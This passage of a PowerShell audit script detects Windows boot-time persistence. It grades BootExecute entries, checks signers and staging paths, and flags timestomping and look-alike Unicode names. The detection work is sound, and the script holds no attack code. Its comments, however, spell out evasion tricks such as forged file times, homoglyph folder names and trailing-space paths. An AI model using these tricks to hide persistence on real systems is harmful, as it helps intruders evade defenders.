        $p = $p -replace '^HKEY_LOCAL_MACHINE\\', 'HKLM:\' -replace '^HKEY_CURRENT_USER\\', 'HKCU:\'
        $key = Get-Item -LiteralPath $p -EA Stop
        $ft = [long]0
        $rc = [DozeSec.RegTime]::RegQueryInfoKey($key.Handle.DangerousGetHandle(),
            $null, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero,
            [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero,
            [IntPtr]::Zero, [ref]$ft)
        if ($rc -ne 0 -or $ft -le 0) { return $null }
        return [datetime]::FromFileTime($ft)
    } catch { return $null }
}

# WHEN did this appear? Registry times are per KEY; file times can be forged.
function Get-WhenLine {
    param([string]$KeyPath = '', [string]$FilePath = '')
    $parts = @()
    if ($KeyPath) {
        $lw = Get-RegKeyLastWrite $KeyPath
        if ($null -ne $lw) { $parts += ("registry key last modified {0}" -f $lw.ToString('yyyy-MM-dd HH:mm:ss')) }
    }
    if ($FilePath) {
        try {
            $f = Get-Item -LiteralPath $FilePath -EA Stop
            $parts += ("file written {0}" -f $f.LastWriteTime.ToString('yyyy-MM-dd HH:mm:ss'))
            # Creation AFTER last-write is the classic timestomp tell, so show
            # creation whenever the two disagree in either direction.
            if ($f.CreationTime -and $f.CreationTime -ne $f.LastWriteTime) {
                $parts += ("created {0}" -f $f.CreationTime.ToString('yyyy-MM-dd HH:mm:ss'))
            }
        } catch {}
    }
    if ($parts.Count -eq 0) { return $null }
    return ("  when: {0}" -f ($parts -join '  |  '))
}

$script:whenCaveatShown = $false
function Write-WhenCaveat {
    if ($script:whenCaveatShown) { return }
    $script:whenCaveatShown = $true
    '  note: registry times are per KEY (any value change updates them) and file times can be forged (timestomping, T1070.006) -- treat them as leads, not proof.'
}

# PURE, and a pinned shared copy (unquoted_service_check.ps1 holds the other).
# The tries CreateProcess makes for an UNQUOTED command line, in order
# (Microsoft, CreateProcessW with no module name): one per prefix that ends
# at a space or a tab, taken as-is when its last path component has a dot,
# with .exe appended when it has none. Only a space and a tab separate: a
# no-break space is part of a name. Every comparison is by character code.
# Returns @( @{ Try; ArgLike } ).
function Get-CreateProcessTries {
    param([string]$CommandLine)
    $out = New-Object System.Collections.ArrayList
    $s = ([string]$CommandLine).TrimEnd(' ', "`t")
    if ($s.Length -eq 0 -or $s[0] -ceq [char]34) { return @() }
    $ends = New-Object System.Collections.ArrayList
    for ($i = 1; $i -lt $s.Length; $i++) {
        if (($s[$i] -ceq [char]32 -or $s[$i] -ceq [char]9) -and $s[$i - 1] -cne [char]32 -and $s[$i - 1] -cne [char]9) { [void]$ends.Add($i) }
    }
    [void]$ends.Add($s.Length)
    foreach ($e in $ends) {
        if ($out.Count -ge $script:MaxTries) { break }
        $pre = $s.Substring(0, $e)
        if ($pre[$pre.Length - 1] -ceq [char]92) { continue }
        $last = $pre.Substring($pre.LastIndexOf([char]92) + 1)
        $tok = @($pre -csplit '[ \t]+')[-1]
        $try = $(if ($last.Contains('.')) { $pre } else { $pre + '.exe' })
        [void]$out.Add(@{ Try = $try; ArgLike = ($tok -cmatch '^[-/]') })
    }
    return @($out.ToArray())
}

# PURE. Windows path arithmetic as strings: Join-Path asks the provider for
# the drive (it fails for a drive this machine lacks, and on Linux for every
# drive), and IO.Path splits on '/' only on Linux, so the self-test would not
# mean what it means on Windows.
function Join-WinPath { param([string]$A, [string]$B) return ($A.TrimEnd('\') + '\' + $B.TrimStart('\')) }
function Get-WinLeaf { param([string]$P) return ([string]$P).Substring((Get-LastIndexOf ([string]$P) '\') + 1) }

# PURE. Text from the registry or the disk, made safe to print: one line, and
# every character outside plain ASCII shown by its number. A key name holding
# a line break could otherwise write a report line of its own, and a letter
# that only LOOKS like K or i (U+212A, U+0130) would pass for one -- the
# report goes through the console's code page, which draws both as the plain
# letter.
$script:ShowEval = [System.Text.RegularExpressions.MatchEvaluator]{
    param($m)
    $c = [int][char]$m.Value
    if ($c -lt 32 -or ($c -ge 127 -and $c -le 159) -or $c -eq 8232 -or $c -eq 8233) { ' ' } else { '<U+{0:X4}>' -f $c }
}
function Get-CleanText {
    param([string]$Text)
    return ([regex]::Replace([string]$Text, '[^\x20-\x7E]', $script:ShowEval)).Trim(' ')
}

# PURE. A drive-rooted path as Windows itself normalises it (Microsoft, "File
# path formats on Windows systems"): '.' and '..' are resolved, repeated and
# forward slashes are one backslash, a segment loses ONE trailing period, and
# the last segment loses every trailing period and space. So
# "C:\Users\.\Public", "C:\Users\\Public" and "C:\Windows\Tasks." are judged
# as the folders they are. A folder name keeps a trailing SPACE: Windows does.
function Get-NormalWinPath {
    param([string]$P)
    $p0 = [string]$P
    if ($p0 -cnotmatch '^[A-Za-z]:[\\/]') { return $p0 }
    $segs = @($p0.Substring(3) -csplit '[\\/]')
    $keep = New-Object System.Collections.Generic.List[string]
    for ($i = 0; $i -lt $segs.Count; $i++) {
        $seg = [string]$segs[$i]
        if ($seg.Length -eq 0 -or (Test-Same $seg '.')) { continue }
        if (Test-Same $seg '..') { if ($keep.Count) { $keep.RemoveAt($keep.Count - 1) }; continue }
        if ($seg -cnotmatch '^\.+\z') {
            if ($i -eq $segs.Count - 1) { $seg = $seg.TrimEnd('.', ' ') }
            elseif ((Test-Ends $seg '.') -and -not (Test-Ends $seg '..')) { $seg = $seg.Substring(0, $seg.Length - 1) }
        }
        if ($seg.Length -eq 0) { continue }
        $keep.Add($seg)
    }
    return ($p0.Substring(0, 2) + '\' + ($keep.ToArray() -join '\'))
}

# PURE. A file name with no folder that may be looked up on the search path:
# no separator, no drive, no stream, no wildcard, not a device.
function Test-PlainName {
    param([string]$Name)
    $n = [string]$Name
    if ($n.Length -eq 0 -or $n.Length -gt 255) { return $false }
    if ($n -cmatch '[\\/:*?"<>|\x00-\x1F]') { return $false }
    if ((Get-AsciiFold $n) -cmatch $script:DeviceNameRx) { return $false }
    return $true
}

# PURE. May this path be opened? Only a plain file path on a drive Windows
# reports as local and fixed, short enough for CreateProcess to run. Not a
# network path, not a drive that is mapped, removable or missing, not a
# device name, not a stream, not a name no file can have. (An external USB
# disk or a mounted disk image can report as fixed too.) $DriveKind: drive
# letter -> the DriveType word.
function Test-OpenablePath {
    param([string]$Path, [scriptblock]$DriveKind)
    $p = [string]$Path
    if ($p.Length -gt $script:MaxPath) { return $false }
    if ($p -cnotmatch '^[A-Za-z]:\\') { return $false }
    if ($p.Substring(2) -cmatch '[:*?"<>|\x00-\x1F]') { return $false }
    foreach ($seg in @((Get-AsciiFold $p.Substring(3)) -csplit '\\')) {
        if ($seg -cmatch $script:DeviceNameRx) { return $false }
    }
    $k = ''
    try { $k = [string](& $DriveKind $p.Substring(0, 1)) } catch { $k = '' }
    return (Test-Same $k 'Fixed')
}

# PURE. A normalised path that NO file can have, so Windows cannot run it:
# too long for CreateProcess, a character no file name holds, or a colon in
# a folder name. (A colon in the LAST name is a stream, which can exist.)
function Test-ImpossibleName {
    param([string]$Path)
    $p = [string]$Path
    if ($p.Length -gt $script:MaxPath) { return $true }
    if ($p -cnotmatch '^[A-Za-z]:\\') { return $false }
    $rest = $p.Substring(3)
    if ($rest -cmatch '[*?"<>|\x00-\x1F]') { return $true }
    $segs = @($rest -csplit '\\')
    for ($i = 0; $i -lt $segs.Count - 1; $i++) { if ($segs[$i].Contains(':')) { return $true } }
    return $false
}

function Get-MaxSev {
    param([string]$A, [string]$B)
    if ($A -eq 'CRITICAL' -or $B -eq 'CRITICAL') { return 'CRITICAL' }
    if ($A -eq 'WARNING'  -or $B -eq 'WARNING')  { return 'WARNING' }
    return 'OK'
}

# The marker IS the route to the findings ledger. True when it was written
# (or there was nothing to write); the caller withholds its done marker when
# one could not be, so the bats raise "produced no verdict".
function Write-Marker {
    param([string]$Name, [string]$Sev)
    if ($Sev -eq 'OK') { return $true }
    # A severity word, 'done', or a count (the deferral marker): nothing else
    # is written where the bats will read it.
    # (Self-contained: tests\marker_selftest.ps1 lifts this function out alone.)
    $w = [string]$Sev
    if (-not ($w -ceq 'WARNING' -or $w -ceq 'CRITICAL' -or $w -ceq 'done' -or $w -cmatch '^[0-9]{1,4}\z')) { return $false }
    try {
        if (-not (Test-Path -LiteralPath $MarkerDir)) { New-Item -ItemType Directory -Path $MarkerDir -Force -ErrorAction Stop | Out-Null }
        Set-Content -LiteralPath (Join-Path $MarkerDir ("dz_{0}.txt" -f $Name)) -Value $Sev -Encoding ASCII -ErrorAction Stop
        return $true
    } catch { return $false }
}

function Get-OneLine {
    param([string]$Text)
    return (([string]$Text) -creplace '\s+', ' ').Trim(' ')
}

# The one door to the disk for a path that came from the registry. $Probe: a
# path -> @{ State = signed|unsigned|unverified|absent|unread|dir|reparse; CN;
# Status; Why; RealPath; OriginalName; Pe; Link }. It is called ONLY for a
# path Test-OpenablePath allows; anything else comes back 'notlocal' without
# being touched. 'reparse' is the probe saying the path runs through a link
# or a placeholder, which it did not follow. A probe that throws, or answers
# with nothing, is 'unread' -- never 'absent'. RealPath is the path as the
# disk spells it when the probe could tell, else the normalised path as given.
function Get-FileFacts {
    param([string]$Path, [scriptblock]$Probe, [scriptblock]$DriveKind)
    $p = Get-NormalWinPath $Path
    if (-not (Test-OpenablePath $p $DriveKind)) { return @{ State = 'notlocal'; RealPath = $p } }
    $f = $null
    try { $f = & $Probe $p } catch { $f = @{ State = 'unread'; Why = (Get-OneLine $_.Exception.Message) } }
    $g = @{ State = 'unread'; Why = 'the file probe gave no answer'; RealPath = $p }
    if ($f -is [hashtable]) { foreach ($k in @($f.Keys)) { $g[$k] = $f[$k] } }
    if (-not $g.RealPath) { $g.RealPath = $p }
    $g.RealPath = Get-NormalWinPath ([string]$g.RealPath)
    return $g
}

# Is a file there, by a probe's answer? (Anything but "not there": a file
# that could not be read is there.)
function Test-Present {
    param($Facts)
    $s = [string]$Facts.State
    return (-not ($s -eq 'absent' -or $s -eq 'dir' -or $s -eq 'notlocal' -or $s -eq 'reparse'))
}

# The one way a name without a folder is looked up. $Which: a plain file
# name -> its full path on this account's search path, or ''. Never called
# for a name that holds a drive, a separator, a stream or a device name.
function Find-OnSearchPath {
    param([string]$Name, [scriptblock]$Which)
    if (-not (Test-PlainName $Name)) { return '' }
    $w = ''
    try { $w = [string](& $Which $Name) } catch { $w = '' }
    return $w
}

# PURE. The decisions of a walk down a path, before anything on it is opened
# -- kept apart from the disk so they can be tested: top down, every folder
# and the file itself.
#   - A link or a placeholder is never followed: a link on this drive can
#     lead to a network path. ('reparse')
#   - Only "not found" ends the walk as absent. A folder whose attributes
#     could not be read is 'unread', and nothing below it is touched.
#   - A folder name that ends in a space or a period is looked for, exactly,
#     in the list of names of the folder that holds it -- and only AFTER that
#     folder has itself been walked. Windows keeps such a name (Microsoft,
#     "File path formats on Windows systems") while .NET may trim it and
#     open another path, so nothing below it is opened.
# $Attr: path -> @{ Ok; Value (attributes) } | @{ Missing = $true } | @{ Why; Denied }
# $Tag:  path -> the reparse tag, or $null when it could not be read
# $List: folder -> @{ Ok; Names } | @{ Missing = $true } | @{ Why; Denied }
# Returns @{ State = go | absent | unread | reparse; Why; Denied (unread:
# the answer was "access denied", which a standard-user token can explain);
# Link; Have (the part of the path that was found on disk, '' when none);
# Leaf (go only: present | missing) }.
function Get-PathWalk {
    param([string]$Path, [scriptblock]$Attr, [scriptblock]$Tag, [scriptblock]$List)
    $segs = @(([string]$Path).Substring(3) -csplit '\\')
    $acc = ([string]$Path).Substring(0, 2)
    $have = ''
    for ($i = 0; $i -lt $segs.Count; $i++) {
        $seg = [string]$segs[$i]
        if ($i -lt $segs.Count - 1 -and ((Test-Ends $seg ' ') -or (Test-Ends $seg '.'))) {
            $l = & $List ($acc + '\')
            if (-not ($l -is [hashtable])) { return @{ State = 'unread'; Why = 'the folder could not be listed'; Have = $have } }
            if ($l.Missing) { return @{ State = 'absent'; Have = $have } }
            if (-not $l.Ok) { return @{ State = 'unread'; Why = [string]$l.Why; Denied = [bool]$l.Denied; Have = $have } }
            $base = $seg.TrimEnd('.', ' ')
            foreach ($n in @($l.Names)) {
                # A name ending in a space is kept as it is; one ending in
                # periods may be read either way, so any name that begins
                # like it counts.
                if ((Test-SameName ([string]$n) $seg) -or ((Test-Ends $seg '.') -and (Test-StartsName ([string]$n) $base))) {
                    return @{ State = 'unread'; Why = 'it lies under a folder whose name ends in a space or a period, which this audit does not open'; Have = $have }
                }
            }
            return @{ State = 'absent'; Have = $have }
        }
        $acc = $acc + '\' + $seg
        $a = & $Attr $acc
        if (-not ($a -is [hashtable])) { return @{ State = 'unread'; Why = 'its attributes could not be read'; Have = $have } }
        if ($a.Missing) {
            # A folder on the way that is not there: the path is not there.
            # The file itself is left to the caller, who asks its folder.
            if ($i -lt $segs.Count - 1) { return @{ State = 'absent'; Have = $have } }
            return @{ State = 'go'; Have = $have; Leaf = 'missing' }
        }
        if (-not $a.Ok) { return @{ State = 'unread'; Why = [string]$a.Why; Denied = [bool]$a.Denied; Have = $have } }
        $v = [int]$a.Value
        if (($v -band 0x400) -ne 0) {
            # 0x80000017 (WOF) is a file Windows itself keeps compressed: not
            # a link, not a placeholder. Any other tag, or none readable, is.
            $t = & $Tag $acc
            if ($null -eq $t -or [uint32]$t -ne [uint32]2147483671) { return @{ State = 'reparse'; Link = $acc; Have = $have } }
        }
        # A file where a folder is needed: nothing can lie below it.
        if ($i -lt $segs.Count - 1 -and ($v -band 0x10) -eq 0) { return @{ State = 'absent'; Have = $have } }
        $have = $acc
    }
    return @{ State = 'go'; Have = $have; Leaf = 'present' }
}

# PURE, by name: the ACL is not read. Directly in System32 or SysWOW64?
function Test-InSystemDir {
    param([string]$P, [string]$SystemRoot)
    $q = Get-AsciiFold ([string]$P)
    $root = (Get-AsciiFold $SystemRoot).TrimEnd('\')
    foreach ($d in @('\system32\', '\syswow64\')) {
        $pre = $root + $d
        if ((Test-Starts $q $pre) -and $q.Length -gt $pre.Length -and -not $q.Substring($pre.Length).Contains('\')) { return $true }
    }
    return $false
}

# PURE, by name. A place only an administrator can put a file on a default
# install: the Windows folder (less the folders users can write), Program
# Files on the system drive, and the root of the system drive. The folder's
# permissions are NOT read.
function Test-AdminOnlyPath {
    param([string]$P, [string]$SystemRoot)
    $q = Get-AsciiFold (Get-NormalWinPath ([string]$P))
    $root = (Get-AsciiFold $SystemRoot).TrimEnd('\')
    if (Test-Starts $q ($root + '\')) {
        # Every name Windows keeps under its own folder is plain ASCII. A
        # letter outside it could be one the disk reads as an ASCII letter
        # (which letters it folds is not measured here), and "Trac<dotless
        # i>ng" would then be the user-writable Tracing folder under a
        # spelling the list below does not hold: not judged by name.
        if ($q -cmatch '[^\x20-\x7E]') { return $false }
        return (($q + '\') -cnotmatch $script:UserWritableWindowsRx)
    }
    $drive = $root.Substring(0, 2)
    foreach ($pf in @('\program files\', '\program files (x86)\')) {
        if ((Test-Starts $q ($drive + $pf)) -and $q.Length -gt ($drive + $pf).Length) { return $true }
    }
    # A file directly in the root of the system drive.
    return ((Test-Starts $q ($drive + '\')) -and $q.Length -gt 3 -and -not $q.Substring(3).Contains('\'))
}

# PURE. A staging folder anywhere in the text, as Windows would read the
# paths in it. The text is normalised as a whole first -- forward slashes,
# doubled separators, '.', 'x\..' and a trailing period on a folder name --
# so "\Users\.\Public\x", "/Users/Public/x" and "..\..\Users\Public\x" are
# found with or without a drive letter, and "...\Temp\..\x.exe" (which is
# NOT in Temp) is not. The pattern is a literal folder name, so normalising
# can only uncover a spelling that was hiding one. $Skip: text to leave out
# (a log file msiexec is told to write).
function Test-StagingText {
    param([string]$Text, [string]$Skip = '')
    $t = Get-AsciiFold ([string]$Text)
    if ($Skip) { $t = $t.Replace((Get-AsciiFold $Skip), ' ') }
    $t = $t.Replace('/', '\')
    for ($i = 0; $i -lt 32; $i++) {
        $u = $t -creplace '\\(?:\.?\\)+', '\'
        $u = $u -creplace '([^\\. \t"])\.(?=\\)', '$1'
        $u = $u -creplace '\\[^\\ \t":]+\\\.\.(?=\\|\z|[ \t"])', ''
        if (Test-Same $u $t) { break }
        $t = $u
    }
    if ($t -cmatch $script:StagingRx) { return $true }
    # The staging folder itself as the last thing named: "C:\Users\Public"
    # in quotes, or at the end of the line.
    return ($t -cmatch '\\(?:temp|downloads|users\\public)(?:"|\z)')
}

# PURE. The first word of a command line: a quoted path, or up to the space.
function Get-FirstToken {
    param([string]$Line)
    $l = ([string]$Line).Trim(' ', "`t")
    if ($l.Length -gt 0 -and $l[0] -ceq [char]34) { $e = Get-IndexOf $l '"' 1; if ($e -gt 1) { return $l.Substring(1, $e - 1) } }
    return @($l -csplit '[ \t]+')[0]
}

# PURE. Is the signer Microsoft itself? The whole name, not its beginning.
function Test-MicrosoftSigner {
    param([string]$CN)
    return (Test-InList ([string]$CN) $script:MicrosoftSigners)
}

# PURE. The name a file was built with (its version resource), lower case,
# without the ".mui" Windows adds when the resource lives in a language file
# (MEASURED on the runner: System32\rundll32.exe reads 'RUNDLL32.EXE.MUI',
# the SysWOW64 one 'RUNDLL32.EXE').
function Get-BuiltName {
    param($Facts)
    $o = Get-AsciiFold (([string]$Facts.OriginalName).Trim(' '))
    if (Test-Ends $o '.mui') { $o = $o.Substring(0, $o.Length - 4) }
    return $o
}

# PURE. The line that explains "<U+....>", added once when a report holds
# one. (The report goes through the console's code page, which would draw a
# look-alike letter as the plain one, so such a character is shown by its
# number.)
function Get-CodePointNote {
    param([string[]]$Lines)
    foreach ($l in @($Lines)) {
        if (([string]$l) -cmatch '<U\+[0-9A-F]{4}>') {
            return "[INFO] A <U+....> in a line above is ONE character outside plain ASCII that is in the entry itself, shown by its number. Windows' own folders and programs have none in their names, so in such a name it is a reason to look twice: a name can be made to look like another this way. In another vendor's folder it is usually a letter of your language."
        }
    }
    return ''
}

# PURE. Is this BootExecute entry Windows' own disk check? autochk with only
# switches (/k:C, /q, /v, /m, /p ...), `*` and \??\<volume> arguments, with or
# without the `autocheck` keyword, separated by spaces or tabs and nothing
# else. Anything else -- another program, or an argument of another shape --
# is raised.
function Test-AutochkEntry {
    param([string]$Entry)
    return ((Get-AsciiFold ([string]$Entry)) -cmatch '^[ \t]*(autocheck[ \t]+)?autochk(\.exe)?([ \t]+(\*|/[a-z]+(:[a-z0-9]{1,8})?|\\\?\?\\([a-z]:|volume\{[0-9a-f-]+\})\\?))*[ \t]*\z')
}

# PURE. The native image a BootExecute entry runs. Session Manager takes the
# first word after its optional keywords (autocheck, async, debug) and looks
# for it in System32, adding .exe; a \??\X: path or a drive path names the
# file itself. Any other native path, and a network path, is returned as it
# is: named, never opened. The path is normalised, so a name that climbs out
# of System32 is not "in" it.
function Get-NativeImagePath {
    param([string]$Entry, [string]$SystemRoot = $env:SystemRoot)
    $e0 = ([string]$Entry).Trim(' ', "`t")
    # Keywords are found in the folded text and cut from the text as written
    # (folding A-Z keeps every position).
    $k = [regex]::Match((Get-AsciiFold $e0), '^(?:(?:autocheck|async|debug)(?:[ \t]+|\z))+')
    $e = $e0.Substring($k.Length)
    $tok = @($e -csplit '[ \t]+')[0]
    # A quoted image is read whole. If Session Manager does not honour the
    # quotes nothing runs; if it does, this is the file.
    if ($e.Length -gt 0 -and $e[0] -ceq [char]34) {
        $q = Get-IndexOf $e '"' 1
        if ($q -gt 1) { $tok = $e.Substring(1, $q - 1).Trim(' ', "`t") } else { $tok = $tok.Trim('"') }
    }
    if ($tok.Length -eq 0) { return '' }
    $tf = Get-AsciiFold $tok
    if ($tf -cmatch '^\\\?\?\\unc\\') { return ('\\' + $tok.Substring(8)) }
    if ($tf -cmatch '^\\\?\?\\[a-z]:[\\/]') { $tok = $tok.Substring(4) }
    elseif ($tf -cmatch '^\\systemroot\\') { $tok = $SystemRoot.TrimEnd('\') + $tok.Substring(11) }
    elseif ($tok -cmatch '^[\\/]') { return $tok }
    elseif ($tok -cnotmatch '^[A-Za-z]:[\\/]') { $tok = Join-WinPath (Join-WinPath $SystemRoot 'System32') $tok }
    $tok = $tok.Replace('/', '\')
    if (-not (Get-WinLeaf $tok).Contains('.')) { $tok = $tok + '.exe' }
    return (Get-NormalWinPath $tok)
}

# PURE. One BootExecute-family entry. $Facts is Get-FileFacts' answer for the
# image -- for the stock entry, for autochk.exe itself. Only the stock
# autochk entry, run by Microsoft's own autochk.exe, is OK.
function Get-BootEntryVerdict {
    param([string]$Value, [string]$Entry, [string]$Image, $Facts, [string]$SystemRoot = $env:SystemRoot)
    $e = Get-CleanText $Entry
    $img = Get-CleanText $Image
    $st = [string]$Facts.State
    $tech = '(T1547.001)'
    if (Test-AutochkEntry $Entry) {
        if ($st -eq 'signed' -and (Test-MicrosoftSigner ([string]$Facts.CN))) {
            # Microsoft's own file -- but is it autochk? Another of its native
            # tools copied over autochk.exe would run under the stock entry.
            # (A file that carries no built-in name is accepted: what
            # autochk.exe reports is RECALLED, not measured.)
            $built = Get-BuiltName $Facts
            if ($built.Length -gt 0 -and -not (Test-Same $built 'autochk.exe')) { return @{ Sev = 'WARNING'; Line = "[WARNING] $Value entry '$e' is the stock disk-check entry, but the program it runs before Windows starts ($img) was built as '$(Get-CleanText $built)', not as autochk.exe -- another Microsoft tool under the disk check's name. It runs at the NEXT START of Windows: do not restart before you have read this $tech." } }
            return @{ Sev = 'OK'; Line = "[OK] ${Value}: $e (Windows' boot-time disk check, the stock entry)" }
        }
        if ($st -eq 'signed') { return @{ Sev = 'CRITICAL'; Line = "[CRITICAL] $Value entry '$e' is the stock disk-check entry, but the program it runs before Windows starts ($img) is signed by $(Get-CleanText ([string]$Facts.CN)), not by Microsoft $tech." } }
        if ($st -eq 'unsigned') { return @{ Sev = 'CRITICAL'; Line = "[CRITICAL] $Value entry '$e' is the stock disk-check entry, but the program it runs before Windows starts ($img) is not validly signed ($($Facts.Status)) $tech." } }
        if ($st -eq 'absent' -or $st -eq 'dir') { return @{ Sev = 'WARNING'; Line = "[WARNING] $Value entry '$e' is the stock disk-check entry, but $img is not on disk -- Windows' own disk check is missing $tech." } }
        return @{ Sev = 'WARNING'; Line = "[WARNING] $Value entry '$e' is the stock disk-check entry, but the program it runs ($img) could not be verified ($(Get-CleanText ([string]$Facts.Why))) -- not graded $tech." }
    }
    if (([string]$Entry).Length -gt $script:MaxBootEntryLength) { return @{ Sev = 'WARNING'; Line = "[WARNING] $Value entry is $(([string]$Entry).Length) characters long -- not parsed; no boot program needs that. It begins: $($e.Substring(0, [Math]::Min(120, $e.Length))) $tech." } }
    if (([string]$Image).Length -eq 0) { return @{ Sev = 'WARNING'; Line = "[WARNING] $Value entry '$e' names no program this check could read -- read it by hand; Session Manager runs what this value holds before Windows starts $tech." } }
    $run = "$Value entry '$e' runs $img before Windows starts, as SYSTEM"
    if (Test-StagingText $Image) { return @{ Sev = 'CRITICAL'; Line = "[CRITICAL] $run, from a staging path $tech." } }
    if ($st -eq 'notlocal' -or $st -eq 'reparse') { return @{ Sev = 'WARNING'; Line = "[WARNING] $Value entry '$e' names $img, which is not a plain file on a local fixed drive -- not opened by this audit. Session Manager would run it before Windows starts $tech." } }
    if ($st -eq 'absent' -or $st -eq 'dir') { return @{ Sev = 'WARNING'; Line = "[WARNING] $Value entry '$e' names $img, which is not on disk -- Windows skips it at boot. A leftover of uninstalled software, or an implant whose file was removed or is yet to be dropped $tech." } }
    if ($st -eq 'unread') { return @{ Sev = 'WARNING'; Line = "[WARNING] $Value entry '$e' names $img, whose file could not be read ($(Get-CleanText ([string]$Facts.Why))) -- not graded $tech." } }
    if ($st -eq 'unverified') { return @{ Sev = 'WARNING'; Line = "[WARNING] $run, and its signature could not be verified ($(Get-CleanText ([string]$Facts.Why))) $tech." } }
    if ($st -ne 'signed') { return @{ Sev = 'CRITICAL'; Line = "[CRITICAL] $run, and it is not validly signed ($($Facts.Status)) $tech." } }
    $real = [string]$Facts.RealPath
    if ($real.Length -eq 0) { $real = $Image }
    if (Test-StagingText $real) { return @{ Sev = 'CRITICAL'; Line = "[CRITICAL] $run, from a staging path ($(Get-CleanText $real)) $tech." } }
    $cn = Get-CleanText ([string]$Facts.CN)
    if (Test-MicrosoftSigner ([string]$Facts.CN)) {
        $inSys = Test-InSystemDir $real $SystemRoot
        # The one Microsoft entry with a known cause, by its exact form
        # (RECALLED from servicing troubleshooting, not measured).
        $servicing = (Get-AsciiFold (Join-WinPath (Join-WinPath $SystemRoot 'System32') 'poqexec.exe')) + ' /display_progress \systemroot\winsxs\pending.xml'
        if ((Test-Same $Value 'SetupExecute') -and (Test-Same (Get-AsciiFold ([string]$Entry).Trim(' ', "`t")) $servicing)) {
            return @{ Sev = 'WARNING'; Line = "[WARNING] $run -- signed by $cn. This is the entry Windows servicing leaves while an update waits for a restart. If Windows Update says a restart is pending, that restart finishes the update and removes the entry. If no update is pending, find out what put it there before you restart $tech." }
        }
        $where = ''
        if (-not $inSys) { $where = ' It does not sit in System32, where Windows keeps its own boot programs.' }
        return @{ Sev = 'WARNING'; Line = "[WARNING] $run -- signed by $cn, but it is not the disk check.$where It runs at the NEXT START of Windows: do not restart before you have read the whole entry. A native tool does what it is told (autofmt formats a volume) $tech." }
    }
    return @{ Sev = 'WARNING'; Line = "[WARNING] $run -- signed by $cn. Antivirus boot-time scanners register here; anything else is persistence. It runs at the next start of Windows $tech." }
}

# PURE. The BootExecute family as a whole. $Reads maps each value name to a
# Read-RegValueState answer; $Probe and $DriveKind are Get-FileFacts'.
function Get-BootReport {
    param([hashtable]$Reads, [scriptblock]$Probe, [scriptblock]$DriveKind, [string]$KeyLabel, [string]$SystemRoot = $env:SystemRoot)
    $lines = New-Object System.Collections.Generic.List[string]
    $sev = 'OK'; $gap = 'OK'; $hits = New-Object System.Collections.Generic.List[string]
    $n = 0
    $autochk = Join-WinPath (Join-WinPath $SystemRoot 'System32') 'autochk.exe'
    foreach ($v in $script:BootValues) {
        $r = $Reads[$v]
        if ($null -eq $r) { continue }
        if ($r.State -eq 'nokey') {
            if (Test-Same $v 'BootExecute') { $lines.Add("[WARNING] BootExecute check NOT performed -- the Session Manager key ($KeyLabel) is not there. Every Windows has it, so the read did not reach the real key; a program run before Windows starts would go unseen (T1547.001)."); $gap = 'WARNING' }
            continue
        }
        if ($r.State -eq 'unreadable') {
            $lines.Add("[WARNING] $v check NOT performed -- $KeyLabel could not be read ($($r.Error)), so a program run before Windows starts would go unseen (T1547.001).")
            $gap = 'WARNING'; continue
        }
        if ($r.State -eq 'absent') {
            if (Test-Same $v 'BootExecute') { $lines.Add("[INFO] BootExecute value absent -- Windows normally holds 'autocheck autochk *' there, so the boot-time disk check is not registered. Nothing runs from it.") }
            continue
        }
        # A fault inside this check must never read as a clean value: it is
        # named on the value it happened on.
        try {
            # Windows writes these values as text (REG_MULTI_SZ). Any other kind
            # is not a form Windows writes, and is not read as a list of bytes.
            $kind = [string]$r.Kind
            if ($kind.Length -gt 0 -and -not (Test-InList $kind @('MultiString', 'String', 'ExpandString'))) {
                $lines.Add("[WARNING] $v entry is not text: the value is stored as $kind, which Windows never writes there -- not graded as a program; read it by hand (T1547.001).")
                $sev = Get-MaxSev $sev 'WARNING'; continue
            }
            $entries = @($r.Value | ForEach-Object { [string]$_ } | Where-Object { $_.Trim(' ', "`t").Length -gt 0 })
            if ($entries.Count -gt $script:MaxBootEntries) {
                $lines.Add("[WARNING] $v entry list holds $($entries.Count) entries; only the first $($script:MaxBootEntries) were graded -- Windows keeps one there (T1547.001).")
                $sev = Get-MaxSev $sev 'WARNING'
                $entries = @($entries | Select-Object -First $script:MaxBootEntries)
            }
            foreach ($e in $entries) {
                $n++
                $img = ''
                # Not looked up is 'unread', never 'signed'.
                $facts = @{ State = 'unread'; Why = 'not looked up' }
                if (Test-AutochkEntry $e) { $img = $autochk; $facts = Get-FileFacts $img $Probe $DriveKind }
                elseif ($e.Length -le $script:MaxBootEntryLength) {
                    $img = Get-NativeImagePath -Entry $e -SystemRoot $SystemRoot
                    if ($img.Length -gt 0 -and -not (Test-StagingText $img)) { $facts = Get-FileFacts $img $Probe $DriveKind }
                }
                $x = Get-BootEntryVerdict -Value $v -Entry $e -Image $img -Facts $facts -SystemRoot $SystemRoot
                $lines.Add($x.Line)
                if ($x.Sev -ne 'OK') {
                    $sev = Get-MaxSev $sev $x.Sev
                    if ($img.Length -gt 0 -and (Test-InList ([string]$facts.State) @('signed', 'unsigned', 'unverified')) -and -not (Test-StagingText $img)) { $hits.Add([string]$facts.RealPath) }
                }
            }
        } catch {
            $lines.Add("[WARNING] $v entry list could not be graded -- this check failed on it ($(Get-CleanText (Get-OneLine ([string]$_.Exception.Message)))); read the value by hand (T1547.001).")
            $sev = Get-MaxSev $sev 'WARNING'
        }
    }
    $cp = Get-CodePointNote @($lines.ToArray())
    if ($cp.Length -gt 0) { $lines.Add($cp) }
    if ($sev -eq 'OK' -and $gap -eq 'OK' -and $n -gt 0) { $lines.Add("[OK] BootExecute and its sibling values hold only Windows' own entries ($n graded).") }
    return @{ Lines = @($lines.ToArray()); Sev = $sev; Gap = $gap; Hits = @($hits.ToArray()) }
}

# PURE. A StubPath with its %variables% filled in, the way a 64-bit Windows
# would. A 32-bit PowerShell on a 64-bit Windows is handed the x86 folders
# for %ProgramFiles% and %CommonProgramFiles%; the 64-bit ones are in
# %ProgramW6432% and %CommonProgramW6432%, so those are used instead.
function Expand-StubText {
    param([string]$Raw)
    $t = [string]$Raw
    if ($script:wow64) {
        foreach ($pair in @(@('%programfiles%', '%ProgramW6432%'), @('%commonprogramfiles%', '%CommonProgramW6432%'))) {
            for ($n = 0; $n -lt 16; $n++) {
                $i = Get-IndexOf (Get-AsciiFold $t) ([string]$pair[0])
                if ($i -lt 0) { break }
                $t = $t.Substring(0, $i) + [string]$pair[1] + $t.Substring($i + ([string]$pair[0]).Length)
            }
        }
    }
